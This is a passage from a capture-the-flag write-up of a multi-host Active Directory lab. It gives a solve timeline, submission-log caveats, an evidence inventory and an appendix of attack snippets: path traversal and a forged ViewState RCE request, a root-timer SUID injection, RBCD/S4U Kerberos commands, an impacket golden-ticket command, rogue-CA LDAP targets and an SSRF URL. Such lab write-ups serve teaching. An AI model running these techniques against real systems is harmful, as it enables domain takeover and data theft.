2026-12-21T22:23:12+00:00 SUBMIT DC-CYPHER ... success=True (manual verify: green Correct Answer, 6/21, room progress 75%)
2026-12-22T15:27:43 SUBMIT SUMMIT-DC ... success=False
```

Entries without an explicit offset are host local time (CET, UTC+1 during this run);
the log also contains a local-time `23:23:12` false attempt for DC-CYPHER before the
`22:23:12+00:00` successful attempt.

- **stream-web:** no line exists in this local log (it was submitted before this
  automation log was in use). The room page showed it as accepted.
- **stream-broker:** the only logged line is the `success=False` attempt during the
  instance reset. After the re-arm the room page showed `2/21` (stream-web and
  creek-gw); when creek-fs was accepted it showed `4/21`, so stream-broker was
  accepted in that interval even though no successful submit line exists locally.
- **SUMMIT-DC and summit-wallet:** the SUMMIT-DC automated submit was logged as
  `success=False` at `2026-12-22T15:27:43`; no automated submit line exists for
  summit-wallet. The operator confirmed that the room was closed with all flags
  recovered.

**Raw versus transcript-derived evidence.** Flags 1, 2, 4, 5 and 7 have raw files or
raw service output in `evidence/`; the web.config, broker JSON, creek-fs files, DC-CREEK
flag, IFM log, NTAuth/publication outputs, certificate PEM/DER, read_flag7 log and
certipy log are raw or as-read artefacts. Flags 3, 6 and 8 are transcript-derived
excerpts of terminal output (and the ViewState RCE, the KMS SSRF, the `signd` memory
extraction and the ShardDB decrypt are likewise transcript-derived). No raw HTTP
response for the vault `/unlock` call was saved; the request in the evidence file is
reconstructed from `vault_unlock_s3.py`, which generated it. No end-to-end re-run was
performed after the room closed; the package is a writeup and an as-solved script set,
not a live-validated framework.

## Timeline

| When | Event |
|---|---|
| 2026-12-21 16:25:39 GMT | Flag 1 first captured from `Download.aspx?[redacted]` (raw re-fetch at 18:02:16 GMT). |
| 2026-12-21 18:00:24 local | creek-gw flag accepted by the room (`success=True`; local time, UTC+1). |
| 2026-12-21 evening | Room instance reset; stream-broker first submit recorded `success=False`; after re-arm the broker reported uptime 386 s and `broker.identity` returned Flag 2. |
| 2026-12-21 20:27:52 UTC | creek-fs flag accepted (`21:27:52+01:00`; room page `4/21`, 50%). |
| 2026-12-21 20:45:53 UTC | DC-CREEK flag accepted (`21:45:53+01:00`; room page `5/21`, 62%). |
| 2026-12-21 21:43:54 UTC | `dc_bk_done.txt`: GoogleUpdater task payload ran as `nt authority\system` on DC-CREEK. |
| 2026-12-21 22:18:05 UTC | DC-CREEK IFM completed (`ifm_done.txt`); `ntds.dit` 33,554,432 bytes. |
| 2026-12-21 22:23:12 UTC | DC-CYPHER flag accepted (`6/21`, 75%). |
| 2026-12-21 ~23:44 UTC | DC-CYPHER IFM pulled (file timestamps `00:44` CET on 2026-12-22); parent `krbtgt` and `svc-pkibridge` extracted. |
| 2026-12-22 09:13:59 UTC | First rogue root `SummitBridgeRoot` appended to `NTAuthCertificates` (`flag7_ntauth_add.txt`). |
| 2026-12-22 10:18:14 UTC | `SummitBridgeRoot2` published to NTAuthCertificates, Certification Authorities and AIA (`flag7_publish_ca2.txt`). |
| 2026-12-22 ~10:44 UTC | Flag 7 and the managing partner's memo read from SUMMIT-DC. |
| 2026-12-22 14:22:35 UTC | EfsPotato payload returned `nt authority\system` on summit-sql (`sql105`). |
| 2026-12-22 14:24:18 UTC | `KeyEscrow` restored and `dbo.CustodyKEK` read (`sql107`). |
| 2026-12-22 14:25:12 UTC | `ShardDB.dbo.KeyShards` row 3 decrypted to S3 (`sql108`). |
| 2026-12-22 14:26:04 UTC | Vault `/unlock` returned Flag 8 (`SUCCESS_POLY 0x11b`). |
| 2026-12-22 15:27:43 local | Automated SUMMIT-DC submit recorded `success=False` (14:27:43 UTC). |
| 2026-12-22 after | Operator confirmed all flags recovered and the room closed; writeup and package assembled locally on ParrotOS. |

## Appendix A — reusable request snippets

### A.1 stream-web

```http
GET /Download.aspx?[redacted] HTTP/1.1
Host: 192.168.140.10
```

```http
GET /Download.aspx?file=../web.config HTTP/1.1
Host: 192.168.140.10
```

```http
POST /Default.aspx HTTP/1.1
Host: 192.168.140.10
Content-Type: application/x-www-form-urlencoded

__VIEWSTATE=<forged TypeConfuseDelegate payload>[redacted]=<fresh value from a GET>&txtSearch=news&btnSearch=Search
```

### A.2 stream-broker

```http
GET /api/queues HTTP/1.1
Host: 192.168.140.11:8808
```

```http
GET /api/peek?queue=broker.identity HTTP/1.1
Host: 192.168.140.11:8808
```

### A.3 creek-gw maintenance timer

The injected `pwn.sh` produced these effects on the next root timer tick:

```text
chmod 4755 /usr/bin/bash
cp /root/flag.txt /home/svc-databus/_root__root_flag.txt
```

### A.4 RBCD and S4U

```text
kinit 'RBCDBOT$@CREEK.CYPHER.LOCAL'
kvno -U Administrator 'RBCDBOT$@CREEK.CYPHER.LOCAL'
kvno -I Administrator cifs/CREEK-FS.creek.cypher.local
```

### A.5 DC-CREEK backup intent

`FILE_OPEN_FOR_BACKUP_INTENT = 0x4000` in `bk_get.py` and `bk_overwrite.py`; the
backup-intent read of `Users\Administrator\Desktop\flag.txt` and the overwrite of
`Program Files (x86)\Google\GoogleUpdater\143.0.7482.0\updater.exe` use the
`CREEK-FS$` machine hash.

### A.6 Parent-domain golden ticket

```text
impacket-ticketer -nthash [redacted] \
  -domain creek.cypher.local \
  -domain-sid S-1-5-21-[redacted] \
  -extra-sid S-1-5-21-[redacted],S-1-5-21-[redacted] \
  Administrator
```

### A.7 SUMMIT-DC PKI targets

```text
LDAP://192.168.140.40:389/CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransummit,DC=summit
LDAP://192.168.140.40:389/CN=Ransommit-Summit-RootCA,CN=Certification Authorities,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransummit,DC=summit
LDAP://192.168.140.40:389/CN=Ransommit-Summit-RootCA,CN=AIA,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransummit,DC=summit
```

### A.8 KMS mirror and vault unlock

```http
GET /kms/v1/custody/mirror?target=http%3A%2F%2F127.0.0.1%3A9900%2Fcustody%2Fv1%2Fshard%2FSHARD-VAULT-01 HTTP/1.1
Host: 192.168.140.41:8080
```

```http
POST /unlock HTTP/1.1
Host: 192.168.140.46:8080
Content-Type: application/json

{"key":"[redacted]"}
```

## Appendix B — package contents and provenance

`sq10/` contains the writeup, the as-solved reference scripts and the evidence
bundle. There is no consolidated `cc10.py` framework for this room; the scripts in
`reference/` were used one at a time during the solve and retain the lab addresses,
hashes and credentials from the closed instance.

```text
sq10/
├── README.md
├── cypher-creek-sq10-writeup.md
├── SHA256SUMS
├── evidence/
│   ├── evidence_index.md
│   ├── room_submits.log
│   └── flag1_… through flag8_… captures and excerpts
└── reference/
    ├── forge_viewstate.py / gen_payload.cs
    ├── krb_chain.py / smb_dc_cat.py
    ├── rbcd_samr.py / do_rbcd2.sh
    ├── bk_get.py / bk_overwrite.py / bk_payload2_main.go
    ├── gen_rogue2.py / gen_admin_cert.py / ntauth_add.ps1 / publish_ca2.ps1
    ├── run_certipy_ldap4.py / certipy_ldap_test4.bat / read_flag7.py
    ├── ifm_cc.bat / sql105.ps1 / sql107.ps1 / sql108.ps1 / sys1.bat
    ├── kms_mirror.py / vault_unlock_s3.py
    └── other as-solved helpers retained for audit
```

**Evidence artifacts.**

- `evidence/flag1_streamweb_http.txt` — raw HTTP response for Flag 1.
- `evidence/flag1_webconfig.txt` — raw live `web.config` read through the traversal.
- `evidence/flag1_viewstate_rce.txt` — transcript-derived ViewState/MAC notes.
- `evidence/flag2_broker_identity.txt` — raw `broker.identity` JSON.
- `evidence/flag2_broker_read.txt` — transcript-derived excerpt and re-arm notes.
- `evidence/flag3_creekgw_root.txt` — transcript-derived creek-gw root/flag excerpt.
- `evidence/flag4_creekfs_flag.txt`, `flag4_creekfs_notice.txt` — raw files; `flag4_creekfs_read.txt` — excerpt.
- `evidence/flag5_dccreek_flag.txt` — raw 40-byte flag; `flag5_dccreek_backup_read.txt`, `flag5_dccreek_ifm_log.txt`, `flag5_dccreek_ifm_done.txt`, `flag5_dccreek_secretsdump_excerpt.txt`.
- `evidence/flag6_dccypher_read.txt` — transcript-derived SMB read.
- `evidence/flag7_read_flag7.log` — raw flag + memo; `flag7_certipy_ldap4.log` — raw certipy session; `flag7_ntauth_add.txt`, `flag7_publish_ca2.txt`, `flag7_chain.txt`, `flag7_admin500_cert.pem`, `flag7_rogueca2.der` — raw certificates/outputs.
- `evidence/flag8_kms_secrets.json` — raw secret listing; `flag8_shard1_kms_ssrf.txt`, `flag8_shard2_rp55.txt`, `flag8_shard3_efspotato_system.txt`, `flag8_shard3_restore_kek.txt`, `flag8_shard3_sql108.txt`, `flag8_vault_unlock.txt` — transcript-derived excerpts.
- `evidence/room_submits.log` — local room-submission automation log (see the caveats above).
- `evidence/evidence_index.md` — per-file provenance summary.

## References and artifacts

- `cypher-creek-sq10-writeup.md` — this writeup.
- `README.md` — package description, script inventory and validation notes.
- `evidence/evidence_index.md` — raw versus transcript-derived provenance.
- `evidence/room_submits.log` — local room-submission record.
- `reference/` — as-solved scripts for the ViewState forge, RBCD/Kerberos path,
  backup/restore abuse, IFM/SCM extraction, ADCS rogue CA, certipy LDAP shell, KMS
  SSRF, EfsPotato-adjacent SQL steps, ShardDB decrypt and vault unlock.
- `SHA256SUMS` — SHA-256 manifest for the package files.

---

**Series navigation:** [← SQ9: Dashing Through the CAN-mas](https://github.com/its-sparky/SQ9-AoC-2026-Dashing-Through-the-CANmas_writeup)
